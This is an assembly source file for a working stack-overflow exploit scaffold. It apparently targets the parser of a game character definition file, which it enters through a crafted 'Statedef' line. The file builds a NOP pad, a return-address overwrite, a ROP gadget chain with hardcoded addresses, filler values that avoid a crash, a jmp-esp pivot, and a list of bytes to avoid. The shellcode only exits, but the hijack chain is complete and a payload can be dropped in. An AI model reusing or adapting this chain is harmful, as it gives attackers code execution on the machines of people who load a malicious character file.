BITS 32
org 0
; GautamaBoot SCAFFOLD, single-line. No payload: the header keeps only what is needed
; for the overflow to be survived and for the entry to run cleanly.
;
;   0..8     "Statedef "               keyword required by strimatch
;   9..91    0x90 pad                  the hole before the return address
;   92       ret   -> add esp,0xc ; ret (steps past the 3 reused param slots)
;   96..104  tp/elems/expr = ZERO_BSS  pre-return TPGroupSeek fails cleanly, no fault
;   108      jmp esp                   esp -> 112 after the gadget
;   112      entry: stack alignment, then exit_group(0)
;
; Without the ZERO_BSS slots the pre-return TPGroupSeek(tp,...) dereferences the
; overwritten tp and faults before the chain runs. Without the ret chain the
; function returns into garbage. The alignment keeps esp 16-byte aligned for any
; later call (none is made here). exit_group ends the process cleanly, so loading
; the character never reaches a match.
;
; Must contain none of 00 0a 0d 1a 3b, and no 5d ']', in the header.
buf:
  db "Statedef "
  times 92 - ($ - buf) db 0x90
  dd 0x08048c34                        ; [92]  ret: add esp,0xc ; ret
  dd 0x082d33a1                        ; [96]  tp    = ZERO_BSS
  dd 0x082d33a1                        ; [100] elems = ZERO_BSS
  dd 0x082d33a1                        ; [104] expr  = ZERO_BSS
  dd 0x08232817                        ; [108] jmp esp

entry:                                 ; offset 112
  and esp, -16                         ; 16-byte stack alignment
  xor ebx, ebx
  xor eax, eax
  mov al, 0xfc                         ; exit_group
  int 0x80
